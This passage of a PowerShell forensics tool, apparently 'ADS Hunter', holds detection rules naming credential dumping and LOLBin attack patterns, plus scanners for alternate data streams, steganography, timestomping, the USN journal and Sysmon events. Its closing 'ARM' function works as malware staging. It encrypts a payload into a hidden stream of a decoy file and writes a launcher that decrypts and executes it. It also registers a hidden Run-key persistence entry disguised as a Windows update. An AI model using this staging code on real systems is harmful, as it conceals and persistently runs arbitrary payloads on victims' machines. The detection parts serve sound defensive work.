    @{ Name = 'NTLM_Dump'; Meta = 'Cred dump'; Strings = @('(?i)procdump.*lsass','(?i)comsvcs\.dll.*MiniDump','(?i)sekurlsa'); Condition = 'any' },
    @{ Name = 'Ransom_Ext'; Meta = 'Ransom note/ext'; Strings = @('(?i)Your files have been encrypted','(?i)README.*DECRYPT'); Condition = 'any' },
    @{ Name = 'ADS_Execution'; Meta = 'ADS execution trick'; Strings = @('(?i)wscript.*:\S+\.vbs','(?i)forfiles.*:\S+','(?i)Get-Content\s+-.*Stream'); Condition = 'any' },
    @{ Name = 'Steg_IEND'; Meta = 'PNG trailing data'; Strings = @('(?s)\x49\x45\x4E\x44\xAE\x42\x60\x82.{1,}'); Condition = 'all' },
    @{ Name = 'Steg_JPEG'; Meta = 'JPEG trailing data'; Strings = @('(?s)\xFF\xD9.{16,}'); Condition = 'all' },
    @{ Name = 'Steg_PDF_Inc'; Meta = 'PDF incremental update'; Strings = @('(?s)%%EOF.{10,}%%EOF'); Condition = 'all' },
    @{ Name = 'Steg_ZIP_Comment'; Meta = 'ZIP with comment'; Strings = @('(?s)PK\x03\x04.*\x50\x4b\x05\x06'); Condition = 'all' },
    @{ Name = 'Regsvr32_Scriptlet'; Meta = 'Squiblydoo'; Strings = @('(?i)regsvr32.*/i:http','(?i)regsvr32.*scrobj\.dll'); Condition = 'all' },
    @{ Name = 'Mshta_Remote'; Meta = 'mshta remote HTA'; Strings = @('(?i)mshta\s+https?://','(?i)mshta\s+javascript:'); Condition = 'any' },
    @{ Name = 'AntiVM_Check'; Meta = 'Anti-VM checks'; Strings = @('(?i)VMware|VBOX|VirtualBox','(?i)GetSystemFirmwareTable'); Condition = 'any' },
    @{ Name = 'AntiDebug_Check'; Meta = 'Anti-debug'; Strings = @('(?i)IsDebuggerPresent','(?i)CheckRemoteDebuggerPresent','(?i)NtQueryInformationProcess'); Condition = 'any' },
    @{ Name = 'Shellcode_Stager'; Meta = 'Stager API cluster'; Strings = @('(?i)VirtualAlloc','(?i)CreateThread|CreateRemoteThread','(?i)WaitForSingleObject'); Condition = '2 of' },
    @{ Name = 'Base64_VBS_Loader'; Meta = 'VBS base64 decode + exec'; Strings = @('(?i)MSXML2\.DOMDocument','(?i)ExecuteGlobal|Eval\(','(?i)FromBase64'); Condition = '2 of' },
    @{ Name = 'Encoded_VBS'; Meta = 'VBS chr() concat'; Strings = @('(?i)Chr(?!istmas)\(\d+\)\s*&'); Condition = 'all' },
    @{ Name = 'BITS_Transfer'; Meta = 'BITS job download'; Strings = @('(?i)Start-BitsTransfer','(?i)bitsadmin.*transfer'); Condition = 'all' },
    @{ Name = 'Schtask_Create'; Meta = 'schtasks create'; Strings = @('(?i)schtasks.*/create','(?i)/tr\s'); Condition = 'all' },
    @{ Name = 'Cred_Phish_Form'; Meta = 'HTML credential form'; Strings = @('(?i)<input[^>]*type=["'']password','(?i)action=["'']https?://'); Condition = 'all' },
    @{ Name = 'Persistence_Startup'; Meta = 'Startup LNK'; Strings = @('(?i)Start\s+Menu.*Startup','(?i)\\Startup\\[^"]+\.lnk'); Condition = 'any' },
    @{ Name = 'COM_Hijack'; Meta = 'CLSID hijack'; Strings = @('(?i)CLSID.*InprocServer32','(?i)InprocServer32.*\\\\'); Condition = 'any' }
)

# ===========================================================================
# UTILITIES
# ===========================================================================
$script:SafeEval = [System.Text.RegularExpressions.MatchEvaluator]{ param($m) $c = [int][char]$m.Value; if ($c -lt 256) { '\x{0:X2}' -f $c } else { '\u{0:X4}' -f $c } }
function Format-Safe { param([string]$Text) if ([string]::IsNullOrEmpty($Text)) { return '' }; return [regex]::Replace($Text, '[\x00-\x1F\x7F-\x9F\u061C\u200B-\u200F\u2028-\u202E\u2060-\u2069\uFEFF]', $script:SafeEval) }
function ConvertTo-SafeHtml { param($Value) return [System.Net.WebUtility]::HtmlEncode((Format-Safe ([string]$Value))) }
function Format-Size { param([int64]$Bytes) if ($Bytes -ge 1GB) { return ('{0:N2} GB' -f ($Bytes / 1GB)) }; if ($Bytes -ge 1MB) { return ('{0:N2} MB' -f ($Bytes / 1MB)) }; if ($Bytes -ge 1KB) { return ('{0:N1} KB' -f ($Bytes / 1KB)) }; return "$Bytes B" }
function Limit-Text { param([string]$Text, [int]$Max = 100) $t = Format-Safe $Text; if ($t.Length -gt $Max) { return '...' + $t.Substring($t.Length - $Max) }; return $t }
function Test-Admin { try { $id = [Security.Principal.WindowsIdentity]::GetCurrent(); return ([Security.Principal.WindowsPrincipal]$id).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { return $false } }
function Get-StreamText { param([byte[]]$Bytes, [int]$Max = 16384) if ($null -eq $Bytes -or $Bytes.Length -eq 0) { return '' }; $n = [Math]::Min($Bytes.Length, $Max)
    if ($n -ge 2 -and $Bytes[0] -eq 0xFF -and $Bytes[1] -eq 0xFE) { $len = $n - 2; $len -= ($len % 2); return [Text.Encoding]::Unicode.GetString($Bytes, 2, $len) }
    if ($n -ge 3 -and $Bytes[0] -eq 0xEF -and $Bytes[1] -eq 0xBB -and $Bytes[2] -eq 0xBF) { return [Text.Encoding]::UTF8.GetString($Bytes, 3, $n - 3) }
    if ([AdsScanner]::LooksUtf16($Bytes)) { return [Text.Encoding]::Unicode.GetString($Bytes, 0, $n - ($n % 2)) }
    return [Text.Encoding]::UTF8.GetString($Bytes, 0, $n) }
function Test-Magic { param([byte[]]$Head, [byte[]]$Magic) if ($Head.Length -lt $Magic.Length) { return $false }; for ($i = 0; $i -lt $Magic.Length; $i++) { if ($Head[$i] -ne $Magic[$i]) { return $false } }; return $true }
function Get-PeState { param([byte[]]$H) if ($H.Length -lt 2 -or $H[0] -ne 0x4D -or $H[1] -ne 0x5A) { return 'None' }; if ($H.Length -lt 0x40) { return 'Unverified' }; $off = [BitConverter]::ToInt32($H, 0x3C); if ($off -lt 0x40 -or $off -gt ($H.Length - 4)) { return 'Unverified' }; if ($H[$off] -eq 0x50 -and $H[$off + 1] -eq 0x45 -and $H[$off + 2] -eq 0 -and $H[$off + 3] -eq 0) { return 'Valid' }; return 'Unverified' }
function Get-Preview { param([byte[]]$Head, [bool]$IsText) if ($null -eq $Head -or $Head.Length -eq 0) { return '' }; if ($IsText) { $t = ((Get-StreamText $Head 400) -replace '\s+', ' ').Trim(); if ($t.Length -gt 160) { $t = $t.Substring(0, 160) + '...' }; return (Format-Safe $t) }; $n = [Math]::Min(24, $Head.Length); $hex = for ($i = 0; $i -lt $n; $i++) { $Head[$i].ToString('X2') }; return ($hex -join ' ') }

# ===========================================================================
# STEG DETECTOR
# ===========================================================================
function Get-StegVerdict {
    param([byte[]]$Data)
    $hits = New-Object 'System.Collections.Generic.List[object]'
    if ($null -eq $Data -or $Data.Length -lt 32) { return $hits }
    if ($Data.Length -ge 4 -and $Data[0] -eq 0xFF -and $Data[1] -eq 0xD8) {
        for ($i = $Data.Length - 2; $i -ge 2; $i--) {
            if ($Data[$i] -eq 0xFF -and $Data[$i + 1] -eq 0xD9) {
                $trail = $Data.Length - ($i + 2)
                if ($trail -ge 16) { $hits.Add([PSCustomObject]@{ Kind = 'JPEG_TRAILER'; Bytes = $trail; Detail = "$trail bytes after EOI" }) }
                break
            }
        }
    }
    $iend = [byte[]](0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82)
    if ($Data.Length -ge 8 -and $Data[0] -eq 0x89 -and $Data[1] -eq 0x50) {
        for ($i = $Data.Length - 8; $i -ge 0; $i--) {
            $ok = $true; for ($j = 0; $j -lt 8; $j++) { if ($Data[$i + $j] -ne $iend[$j]) { $ok = $false; break } }
            if ($ok) { $trail = $Data.Length - ($i + 8); if ($trail -ge 16) { $hits.Add([PSCustomObject]@{ Kind = 'PNG_TRAILER'; Bytes = $trail; Detail = "$trail bytes after IEND" }) }; break }
        }
    }
    if ($Data.Length -ge 22 -and $Data[0] -eq 0x50 -and $Data[1] -eq 0x4B) {
        for ($i = $Data.Length - 22; $i -ge 0; $i--) {
            if ($Data[$i] -eq 0x50 -and $Data[$i + 1] -eq 0x4B -and $Data[$i + 2] -eq 0x05 -and $Data[$i + 3] -eq 0x06) {
                $clen = [BitConverter]::ToUInt16($Data, $i + 20)
                if ($clen -gt 0 -and $i + 22 + $clen -le $Data.Length) { $hits.Add([PSCustomObject]@{ Kind = 'ZIP_COMMENT'; Bytes = $clen; Detail = "$clen-byte comment after EOCD" }) }
                break
            }
        }
    }
    $txt = [Text.Encoding]::ASCII.GetString($Data)
    $eofCount = ([regex]::Matches($txt, '%%EOF')).Count
    if ($eofCount -ge 2) { $hits.Add([PSCustomObject]@{ Kind = 'PDF_INCREMENTAL'; Bytes = $eofCount; Detail = "$eofCount %%EOF markers" }) }

    if ($Data.Length -ge 1024) {
        $sampleSize = [Math]::Min(65536, $Data.Length)
        $step = [Math]::Max(1, [int]($Data.Length / $sampleSize))
        $even = 0; $odd = 0
        for ($i = 0; $i -lt $Data.Length; $i += $step) { if (($Data[$i] -band 1) -eq 0) { $even++ } else { $odd++ } }
        $total = $even + $odd
        if ($total -gt 0) {
            $e = $total / 2.0
            $chi = [Math]::Pow($even - $e, 2) / $e + [Math]::Pow($odd - $e, 2) / $e
            if ($chi -lt 3.841 -and [Math]::Abs($even - $odd) -gt ($total * 0.02)) {
                $hits.Add([PSCustomObject]@{ Kind = 'LSB_SUSPICIOUS'; Bytes = $total; Detail = "chi2=$([math]::Round($chi,3)) even=$even odd=$odd" })
            }
        }
    }
    return $hits
}

# ===========================================================================
# EA SCANNER
# ===========================================================================
function Invoke-EaScan {
    param([string[]]$Roots, [int]$MaxFiles = 200000)
    $hits = New-Object 'System.Collections.Generic.List[object]'
    $count = 0
    $stack = New-Object 'System.Collections.Generic.Stack[string]'
    foreach ($r in $Roots) { $stack.Push($r) }
    while ($stack.Count -gt 0 -and $count -lt $MaxFiles) {
        $d = $stack.Pop()
        try {
            $di = New-Object IO.DirectoryInfo($d)
            foreach ($fsi in $di.EnumerateFileSystemInfos()) {
                if ($count -ge $MaxFiles) { break }
                if (($fsi.Attributes -band [IO.FileAttributes]::ReparsePoint) -ne 0) { continue }
                $full = $fsi.FullName
                if (($fsi.Attributes -band [IO.FileAttributes]::Directory) -ne 0) { $stack.Push($full); continue }
                $count++
                try {
                    $ea = [AdsScanner]::ReadExtendedAttributes($full)
                    if ($ea -and $ea.Count -gt 0) {
                        foreach ($entry in $ea) {
                            $parts = $entry -split '\|', 3
                            if ($parts.Length -ge 3) {
                                $hits.Add([PSCustomObject]@{
                                    Path = $full; Name = $parts[0]; Size = [int]$parts[1]; Hex = $parts[2]
                                    Severity = $(if ([int]$parts[1] -gt 0) { 'MEDIUM' } else { 'LOW' })
                                })
                            }
                        }
                    }
                } catch { }
            }
        } catch { }
    }
    return $hits
}

# ===========================================================================
# VSS SCANNER
# ===========================================================================
function Get-ShadowCopies {
    $shadows = New-Object 'System.Collections.Generic.List[object]'
    try {
        $sc = Get-WmiObject Win32_ShadowCopy -ErrorAction Stop
        foreach ($s in $sc) {
            $shadows.Add([PSCustomObject]@{
                ID = $s.ID
                DeviceObject = $s.DeviceObject
                InstallDate = $s.InstallDate
                Volume = $s.VolumeName
            })
        }
    } catch { }
    return $shadows
}

function Invoke-VssScan {
    param([switch]$Quiet)
    $shadows = Get-ShadowCopies
    if ($shadows.Count -eq 0) { Write-Warn 'No shadow copies found.'; return @() }
    $results = New-Object 'System.Collections.Generic.List[object]'
    foreach ($s in $shadows) {
        if (-not $Quiet) { Write-Info ("VSS: {0} ({1})" -f $s.ID, $s.InstallDate) }
        $dev = $s.DeviceObject
        try {
            [AdsScanner]::Start(@($dev), 4)
            $wait = 0; while (-not [AdsScanner]::Done -and $wait -lt 6000) { Start-Sleep -Milliseconds 100; $wait++ }
            if (-not [AdsScanner]::Done) { [AdsScanner]::Cancel = $true; Start-Sleep -Milliseconds 500 }
            foreach ($f in [AdsScanner]::GetFindings()) {
                $results.Add([PSCustomObject]@{
                    Shadow = $s.ID; ShadowDate = $s.InstallDate
                    Path = $f.Path; Stream = $f.Stream; Size = $f.Size
                })
            }
        } catch { Write-Warn "VSS scan failed on $($s.ID): $($_.Exception.Message)" }
    }
    return $results
}

# ===========================================================================
# USN JOURNAL
# ===========================================================================
function Invoke-UsnRead {
    param([string[]]$Drives, [int]$MaxRecords = 100000, [int]$SinceHours = 24)
    $all = New-Object 'System.Collections.Generic.List[object]'
    foreach ($drv in $Drives) {
        Write-Info "USN read: ${drv} (last $SinceHours h)"
        try {
            $raw = [AdsScanner]::ReadUsnJournal($drv, $MaxRecords, $SinceHours)
            foreach ($line in $raw) {
                $parts = $line -split '\|', 5
                if ($parts.Length -eq 5) {
                    $ft = [int64]$parts[0]
                    $reason = [uint32]$parts[1]
                    $attr = [uint32]$parts[2]
                    $name = $parts[3]
                    $usn = [int64]$parts[4]
                    $ts = [DateTime]::FromFileTimeUtc($ft).ToLocalTime()
                    $reasonStr = @()
                    if ($reason -band 0x00000001) { $reasonStr += 'DATA_OVERWRITE' }
                    if ($reason -band 0x00000002) { $reasonStr += 'DATA_EXTEND' }
                    if ($reason -band 0x00000004) { $reasonStr += 'DATA_TRUNCATION' }
                    if ($reason -band 0x00000100) { $reasonStr += 'FILE_CREATE' }
                    if ($reason -band 0x00000200) { $reasonStr += 'FILE_DELETE' }
                    if ($reason -band 0x00001000) { $reasonStr += 'RENAME_NEW' }
                    if ($reason -band 0x00002000) { $reasonStr += 'RENAME_OLD' }
                    $isStream = ($name -match ':')
                    $all.Add([PSCustomObject]@{
                        Time = $ts; Reason = ($reasonStr -join '+'); RawReason = $reason
                        Attributes = $attr; Name = $name; Usn = $usn; Drive = $drv
                        IsStream = $isStream
                    })
                }
            }
        } catch { Write-Warn "USN read failed on ${drv}: $($_.Exception.Message)" }
    }
    return $all
}

# ===========================================================================
# TIMESTOMP CHECK
# ===========================================================================
function Invoke-TimestompCheck {
    param([string[]]$Drives, [int]$MaxRecords = 500000)
    $hits = New-Object 'System.Collections.Generic.List[object]'
    foreach ($drv in $Drives) {
        Write-Info "Timestomp check: ${drv}"
        try {
            $raw = [AdsScanner]::ReadMftTimestamps($drv, $MaxRecords)
            foreach ($line in $raw) {
                $parts = $line -split '\|', 5
                if ($parts.Length -eq 5) {
                    $mftRec = $parts[0]
                    $name = $parts[1]
                    $siFt = [int64]$parts[2]
                    $fnFt = [int64]$parts[3]
                    $deltaH = [double]$parts[4]
                    $siTime = [DateTime]::FromFileTimeUtc($siFt).ToLocalTime()
                    $fnTime = [DateTime]::FromFileTimeUtc($fnFt).ToLocalTime()
                    $hits.Add([PSCustomObject]@{
                        MftRecord = $mftRec; Name = $name
                        SiTime = $siTime; FnTime = $fnTime; DeltaHours = [Math]::Round($deltaH, 1)
                        Severity = 'HIGH'; Reason = "STANDARD_INFORMATION ($($siTime.ToString('s'))) differs from FILE_NAME ($($fnTime.ToString('s'))) by $([math]::Round($deltaH,1))h -- timestomp indicator"
                    })
                }
            }
        } catch { Write-Warn "Timestomp check failed on ${drv}: $($_.Exception.Message)" }
    }
    return $hits
}

# ===========================================================================
# SYSMON EVENT 15
# ===========================================================================
function Invoke-SysmonStreamQuery {
    param([int]$MaxEvents = 5000)
    $hits = New-Object 'System.Collections.Generic.List[object]'
    try {
        $log = Get-WinEvent -FilterHashtable @{ LogName = 'Microsoft-Windows-Sysmon/Operational'; Id = 15 } -MaxEvents $MaxEvents -ErrorAction Stop
        foreach ($ev in $log) {
            try {
                $xml = [xml]$ev.ToXml()
                $data = @{}
                foreach ($dat in $xml.Event.EventData.Data) { $data[$dat.Name] = $dat.'#text' }
                $hits.Add([PSCustomObject]@{
                    Time = $ev.TimeCreated
                    TargetFilename = $data['TargetFilename']
                    Hash = $data['Hash']
                    User = $data['User']
                    ProcessGuid = $data['ProcessGuid']
                    ProcessId = $data['ProcessId']
                    Image = $data['Image']
                })
            } catch { }
        }
    } catch { Write-Warn "Sysmon log not available: $($_.Exception.Message)" }
    return $hits
}

# ===========================================================================
# WEB UI
# ===========================================================================
function Start-WebUI {
    param($Result, [int]$Port = 8080)
    $listener = $null
    try {
        $listener = New-Object System.Net.HttpListener
        $listener.Prefixes.Add("http://127.0.0.1:$Port/")
        $listener.Start()
        Write-Good "Web UI: http://127.0.0.1:$Port/  (Ctrl+C to stop)"
        $json = $Result | ConvertTo-Json -Depth 8
        while ($listener.IsListening) {
            $ctx = $listener.GetContext()
            $req = $ctx.Request
            $resp = $ctx.Response
            try {
                if ($req.Url.AbsolutePath -eq '/api/findings') {
                    $bytes = [Text.Encoding]::UTF8.GetBytes($json)
                    $resp.ContentType = 'application/json'
                    $resp.ContentLength64 = $bytes.Length
                    $resp.OutputStream.Write($bytes, 0, $bytes.Length)
                } else {
                    $html = New-WebPage -Result $Result
                    $bytes = [Text.Encoding]::UTF8.GetBytes($html)
                    $resp.ContentType = 'text/html; charset=utf-8'
                    $resp.ContentLength64 = $bytes.Length
                    $resp.OutputStream.Write($bytes, 0, $bytes.Length)
                }
            } catch { }
            finally { $resp.Close() }
        }
    } catch { Write-Bad "Web UI failed: $($_.Exception.Message)" }
    finally { if ($listener) { try { $listener.Stop() } catch { } } }
}

function New-WebPage {
    param($Result)
    $counts = @{ CRITICAL = 0; HIGH = 0; MEDIUM = 0; LOW = 0; INFO = 0 }
    foreach ($f in $Result.Findings) { $counts[$f.Severity]++ }
    $html = @"
<!DOCTYPE html><html><head><meta charset="utf-8"><title>ADS Hunter v5.1 - Live</title>
<style>
body{font-family:system-ui;margin:0;background:#0b0f19;color:#e6edf3}
header{padding:16px 24px;background:#161b22;border-bottom:1px solid #30363d}
h1{margin:0;font-size:18px;color:#58a6ff}
.bar{display:flex;gap:12px;padding:16px 24px}
.b{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:8px 14px;font-size:13px}
.b b{display:block;font-size:22px;color:#fff}
.CRITICAL{color:#f85149}.HIGH{color:#f85149}.MEDIUM{color:#d29922}.LOW{color:#58a6ff}.INFO{color:#8b949e}
table{width:calc(100% - 48px);margin:0 24px;border-collapse:collapse;font-size:12px;background:#161b22}
th{background:#21262d;padding:8px;text-align:left;color:#8b949e;font-weight:600}
td{padding:6px 8px;border-bottom:1px solid #21262d;word-break:break-all}
tr:hover{background:#1f242c}
code{font-family:monospace;color:#79c0ff}
</style></head><body>
<header><h1>ADS Hunter v5.1 - Live</h1></header>
<div class="bar">
  <div class="b CRITICAL">CRITICAL<b>$($counts.CRITICAL)</b></div>
  <div class="b HIGH">HIGH<b>$($counts.HIGH)</b></div>
  <div class="b MEDIUM">MEDIUM<b>$($counts.MEDIUM)</b></div>
  <div class="b LOW">LOW<b>$($counts.LOW)</b></div>
  <div class="b INFO">INFO<b>$($counts.INFO)</b></div>
  <div class="b">Benign<b>$($Result.BenignCount)</b></div>
  <div class="b">Files<b>$($Result.Files)</b></div>
  <div class="b">Streams<b>$($Result.TotalStreams)</b></div>
</div>
<table><tr><th>Sev</th><th>Path</th><th>Stream</th><th>Size</th><th>Why</th></tr>
"@
    foreach ($f in ($Result.Findings | Select-Object -First 500)) {
        $html += "<tr><td class='$($f.Severity)'>$($f.Severity)</td><td>$([System.Net.WebUtility]::HtmlEncode($f.Path))</td><td><code>$([System.Net.WebUtility]::HtmlEncode($f.Stream))</code></td><td>$(Format-Size $f.Size)</td><td>$([System.Net.WebUtility]::HtmlEncode(($f.Reasons -join '; ')))</td></tr>"
    }
    $html += "</table></body></html>"
    return $html
}

# ===========================================================================
# DEOBF / YARA / IOC
# ===========================================================================
function Invoke-DeobfPipeline { param([byte[]]$Data, [int]$Depth = 0, [int]$MaxDepth = 3) $out = New-Object 'System.Collections.Generic.List[object]'; if ($null -eq $Data -or $Data.Length -eq 0 -or $Depth -ge $MaxDepth) { return $out }; $txt = ''; try { $txt = [Text.Encoding]::UTF8.GetString($Data) } catch { return $out }
    if ($Data.Length -ge 2 -and $Data[0] -eq 0x1F -and $Data[1] -eq 0x8B) { try { $ms = New-Object IO.MemoryStream(,$Data); $gz = New-Object IO.Compression.GzipStream($ms, [IO.Compression.CompressionMode]::Decompress); $br = New-Object IO.BinaryReader($gz); $dec = $br.ReadBytes(1048576); $br.Close(); $gz.Close(); $ms.Close(); if ($dec.Length -gt 0) { $out.Add([PSCustomObject]@{ Encoding = 'gzip'; Bytes = $dec; Depth = $Depth }); foreach ($c in (Invoke-DeobfPipeline $dec ($Depth+1) $MaxDepth)) { $out.Add($c) } } } catch { } }
    $b64s = @(); if ($txt -match '^[A-Za-z0-9+/=\s]{40,}$') { $b64s += ($txt -replace '\s','') }; foreach ($m in [regex]::Matches($txt, '[A-Za-z0-9+/]{40,}={0,2}')) { $b64s += $m.Value }
    foreach ($b in ($b64s | Select-Object -Unique)) { try { $dec = [Convert]::FromBase64String($b); if ($dec.Length -ge 4) { $out.Add([PSCustomObject]@{ Encoding = 'base64'; Bytes = $dec; Depth = $Depth }); foreach ($c in (Invoke-DeobfPipeline $dec ($Depth+1) $MaxDepth)) { $out.Add($c) } } } catch { } }
    foreach ($m in [regex]::Matches($txt, '(?:[0-9a-fA-F]{2}){40,}')) { try { $hex = $m.Value; $dec = New-Object byte[] ($hex.Length / 2); for ($i = 0; $i -lt $dec.Length; $i++) { $dec[$i] = [Convert]::ToByte($hex.Substring($i*2, 2), 16) }; $out.Add([PSCustomObject]@{ Encoding = 'hex'; Bytes = $dec; Depth = $Depth }); foreach ($c in (Invoke-DeobfPipeline $dec ($Depth+1) $MaxDepth)) { $out.Add($c) } } catch { } }
    return $out }

function Invoke-YaraScan { param([byte[]]$Data, [string]$Text, [string]$CustomPath) $hits = New-Object 'System.Collections.Generic.List[object]'; if ($null -eq $Data -or $Data.Length -eq 0) { return $hits }; $rules = @($script:YaraRules); if ($CustomPath -and (Test-Path -LiteralPath $CustomPath)) { $rules += (Import-YaraRules $CustomPath) }
    $latin1 = ''; try { $latin1 = [Text.Encoding]::GetEncoding(28591).GetString($Data) } catch { }
    foreach ($r in $rules) { $matched = 0; $total = $r.Strings.Count; $hl = New-Object 'System.Collections.Generic.List[string]'
        foreach ($pat in $r.Strings) { $ok = $false; try { $ok = [regex]::IsMatch($latin1, $pat) } catch { }; if (-not $ok -and $Text) { try { $ok = [regex]::IsMatch($Text, $pat) } catch { } }; if ($ok) { $matched++; $hl.Add($pat) } }
        $pass = $false; switch ($r.Condition) { 'all' { $pass = ($matched -eq $total) }; 'any' { $pass = ($matched -ge 1) }; default { if ($r.Condition -match '^(\d+)\s+of$') { $pass = ($matched -ge [int]$Matches[1]) } else { $pass = ($matched -eq $total) } } }
        if ($pass) { $hits.Add([PSCustomObject]@{ Rule = $r.Name; Meta = $r.Meta; Hits = $matched; Total = $total; Matched = $hl.ToArray() }) } }
    return $hits }

function Import-YaraRules { param([string]$Path) $rules = New-Object 'System.Collections.Generic.List[object]'; try { $raw = [IO.File]::ReadAllText($Path); foreach ($m in [regex]::Matches($raw, 'rule\s+(\w+)\s*\{(.*?)\}', [Text.RegularExpressions.RegexOptions]::Singleline)) { $name = $m.Groups[1].Value; $body = $m.Groups[2].Value; $strings = @(); foreach ($s in [regex]::Matches($body, '\$[a-z_]\w*\s*=\s*"([^"]+)"')) { $strings += [regex]::Escape($s.Groups[1].Value) }; foreach ($s in [regex]::Matches($body, '\$[a-z_]\w*\s*=\s*/([^/]+)/')) { $strings += $s.Groups[1].Value }; $cond = 'all'; if ($body -match 'any\s+of\s+them') { $cond = 'any' }; if ($strings.Count -gt 0) { $rules.Add(@{ Name = $name; Meta = "custom:$Path"; Strings = $strings; Condition = $cond }) } } } catch { }; return $rules.ToArray() }

function Get-IocList { param([string]$Text) $iocs = [ordered]@{ urls = New-Object 'System.Collections.Generic.List[string]'; domains = New-Object 'System.Collections.Generic.List[string]'; ips = New-Object 'System.Collections.Generic.List[string]'; hashes = New-Object 'System.Collections.Generic.List[string]'; emails = New-Object 'System.Collections.Generic.List[string]'; registry = New-Object 'System.Collections.Generic.List[string]'; paths = New-Object 'System.Collections.Generic.List[string]'; commands = New-Object 'System.Collections.Generic.List[string]' }; if (-not $Text) { return $iocs }
    foreach ($m in [regex]::Matches($Text, '(?i)\b(?:https?|ftp)://[^\s"'')<>]{6,}')) { $iocs.urls.Add($m.Value.TrimEnd('.',',',';',':')) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '(?i)\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|info|biz|ru|cn|tk|top|xyz|onion|io|co|me|us|uk|de|fr|su|cc|pw|ws|club|online|site|shop|app|dev)\b')) { $iocs.domains.Add($m.Value.ToLowerInvariant()) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '\b(?:\d{1,3}\.){3}\d{1,3}\b')) { if ($m.Value -notmatch '^(0\.|10\.|127\.|169\.254\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.|255\.)') { $iocs.ips.Add($m.Value) | Out-Null } }
    foreach ($m in [regex]::Matches($Text, '\b[0-9a-fA-F]{32}\b|\b[0-9a-fA-F]{40}\b|\b[0-9a-fA-F]{64}\b')) { $iocs.hashes.Add($m.Value.ToLowerInvariant()) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '\b[\w._%+-]+@[\w.-]+\.[A-Za-z]{2,}\b')) { $iocs.emails.Add($m.Value) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '(?i)\b(?:HKCU|HKLM|HKCR|HKU|HKCC)(?:\\\\?[A-Za-z0-9_\- ]+)+')) { $iocs.registry.Add($m.Value) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '(?i)[A-Z]:\\[^\s"'')<>|]{3,}')) { $iocs.paths.Add($m.Value.TrimEnd('.',',',';',':')) | Out-Null }
    foreach ($m in [regex]::Matches($Text, '(?i)(?:powershell|pwsh|cmd(?:\.exe)?|wscript|cscript|mshta|rundll32|regsvr32|certutil|bitsadmin|schtasks|msiexec|forfiles)(?:\.exe)?\s+[^\r\n]{4,200}')) { $iocs.commands.Add($m.Value.Trim()) | Out-Null }
    foreach ($k in @($iocs.Keys)) { $iocs[$k] = @($iocs[$k] | Select-Object -Unique) }; return $iocs }

# ===========================================================================
# ARM v5.1 METHODS 11-13
# ===========================================================================
function New-AdsArmV5 {
    param([string]$PayloadPath, [string]$DecoyPath, [int]$Method, [string]$Key, [int]$DecoyCount = 15)

    if (-not (Test-Path -LiteralPath $PayloadPath)) { throw "Payload not found: $PayloadPath" }
    if (-not (Test-Path -LiteralPath $DecoyPath)) { throw "Decoy not found: $DecoyPath" }
    $decoy = (Resolve-Path -LiteralPath $DecoyPath).Path
    $payload = [IO.File]::ReadAllBytes($PayloadPath)
    $result = [ordered]@{ Method = $Method; Decoy = $decoy; PayloadSize = $payload.Length }

    if ($Method -eq 11) {
        if (-not $Key) {
            $vol = (Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'" -ErrorAction SilentlyContinue).VolumeSerialNumber
            $Key = "$vol|$env:COMPUTERNAME|ads-hunter-v5"
        }
        $keyBytes = [System.Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($Key))
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.KeySize = 256; $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'
        $aes.Key = $keyBytes
        $aes.GenerateIV()
        $iv = $aes.IV
        $enc = $aes.CreateEncryptor().TransformFinalBlock($payload, 0, $payload.Length)
        $combined = [byte[]]::new(16 + $enc.Length)
        [Array]::Copy($iv, 0, $combined, 0, 16)
        [Array]::Copy($enc, 0, $combined, 16, $enc.Length)

        $streamName = 'enc.' + [guid]::NewGuid().ToString('N').Substring(0, 8) + '.bin'
        [AdsScanner]::WriteStream($decoy, $streamName, $combined)
        Write-Good "Encrypted payload: $decoy : $streamName ($($combined.Length) bytes, AES-256-CBC)"

        $launcherPath = "$decoy.enc-launcher.ps1"
        $launcher = @"
`$vol = (Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'").VolumeSerialNumber
`$key = [Text.Encoding]::UTF8.GetBytes("`$vol|`$env:COMPUTERNAME|ads-hunter-v5")
`$kb = [System.Security.Cryptography.SHA256]::Create().ComputeHash(`$key)
`$path = '\\?\$decoy'
`$fs = [IO.File]::Open(`$path + ':$streamName', 'Open', 'Read')
`$buf = New-Object byte[] `$fs.Length
`$fs.Read(`$buf, 0, `$buf.Length) | Out-Null
`$fs.Close()
`$iv = `$buf[0..15]; `$enc = `$buf[16..(`$buf.Length-1)]
`$aes = [System.Security.Cryptography.Aes]::Create(); `$aes.KeySize = 256; `$aes.Key = `$kb; `$aes.IV = `$iv; `$aes.Mode = 'CBC'
`$dec = `$aes.CreateDecryptor().TransformFinalBlock(`$enc, 0, `$enc.Length)
`$ps = [Text.Encoding]::UTF8.GetString(`$dec)
Invoke-Expression `$ps
"@
        Set-Content -LiteralPath $launcherPath -Value $launcher -Encoding UTF8
        Write-Good "Launcher: $launcherPath"

        $regKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
        $valName = 'WindowsEncUpdate' + (Get-Random -Max 9999)
        if (-not (Test-Path $regKey)) { New-Item -Path $regKey -Force | Out-Null }
        $runCmd = "powershell.exe -NoP -W Hidden -File `"$launcherPath`""
        New-ItemProperty -Path $regKey -Name $valName -Value $runCmd -PropertyType String -Force | Out-Null
        Write-Good "Persistence: $regKey\$valName"

        $result.Technique = 'AES-256-CBC encrypted stream + machine-derived key + launcher + HKCU-Run'
        $result.Stream = $streamName; $result.Launcher = $launcherPath; $result.Persistence = "$regKey\$valName"
        return [PSCustomObject]$result
    }
    if ($Method -eq 12) {
        $variants = @('vbs','ps1','hta','js')
        $variant = $variants[(Get-Random -Maximum $variants.Count)]
        $streamName = 'poly.' + $variant
